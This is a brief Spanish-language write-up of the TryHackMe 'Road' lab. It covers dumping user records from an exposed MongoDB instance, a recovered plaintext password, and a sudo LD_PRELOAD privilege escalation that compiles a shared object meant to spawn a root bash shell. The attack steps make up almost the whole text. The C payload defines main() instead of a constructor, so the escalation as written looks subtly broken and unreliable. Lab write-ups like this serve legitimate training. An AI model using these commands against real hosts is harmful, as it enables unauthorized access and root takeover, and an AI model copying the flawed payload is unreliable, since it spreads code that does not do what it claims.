# Road - TryHackMe
**IP:** 10.10.103.120

## Explotación de MongoDB
```bash
mongo 10.10.103.120:27017
show dbs
use admin
db.user.find()
```
Credenciales: `webdeveloper:BahamasChapp123!@#`

## Escalada con LD_PRELOAD
```bash
echo 'int main(){setuid(0);system("/bin/bash");}' > evil.c
gcc -shared -o evil.so evil.c -fPIC
sudo LD_PRELOAD=./evil.so /usr/bin/sky_backup_utility
```
